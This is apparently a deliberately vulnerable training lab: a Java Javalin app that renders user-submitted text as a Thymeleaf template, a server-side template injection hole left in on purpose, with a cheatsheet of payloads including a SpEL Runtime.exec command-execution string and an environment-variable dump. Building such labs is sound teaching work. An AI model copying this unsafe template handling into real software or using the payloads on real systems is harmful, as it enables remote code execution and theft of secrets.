package lab;

import io.javalin.Javalin;
import org.thymeleaf.TemplateEngine;
import org.thymeleaf.context.Context;
import org.thymeleaf.templateresolver.StringTemplateResolver;

public class App {
    static final String TITLE = "SSTI Lab — Thymeleaf (Java / Javalin)";
    static final String CHEATSHEET =
        "Probe:   [[${7*7}]]  -> 49  (inline expression)\n" +
        "SpEL:    [[${T(java.lang.Runtime).getRuntime().exec('id')}]]\n" +
        "Env:     [[${T(java.lang.System).getenv()}]]\n" +
        "Note:    th:text=${...} in full HTML; inline [[...]] in text nodes";

    public static void main(String[] args) throws Exception {
        StringTemplateResolver resolver = new StringTemplateResolver();
        resolver.setTemplateMode("HTML");
        TemplateEngine engine = new TemplateEngine();
        engine.setTemplateResolver(resolver);

        var app = Javalin.create().start(8080);

        app.get("/", ctx -> ctx.html(page("[[${7*7}]]", "")));
        app.post("/", ctx -> {
            String payload = ctx.formParam("payload");
            if (payload == null) payload = "";
            String block;
            try {
                Context thyCtx = new Context();
                String result = engine.process(payload, thyCtx);
                block = "<h2>Result</h2><pre>" + esc(result) + "</pre>";
            } catch (Exception e) {
                block = "<h2>Error</h2><pre>" + esc(e.getMessage()) + "</pre>";
            }
            ctx.html(page(payload, block));
        });
    }

    static String page(String payload, String resultBlock) {
        return String.format("""
<!DOCTYPE html>
<html><head><title>%s</title></head><body>
<h1>%s</h1>
<form method="POST" action="/">
  <textarea name="payload" rows="6" cols="80">%s</textarea><br><br>
  <input type="submit" value="Render">
</form>
%s
<hr><h2>Cheatsheet</h2><pre>%s</pre>
</body></html>""", TITLE, TITLE, esc(payload), resultBlock, esc(CHEATSHEET));
    }

    static String esc(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;")
                .replace(">", "&gt;").replace("\"", "&quot;");
    }
}
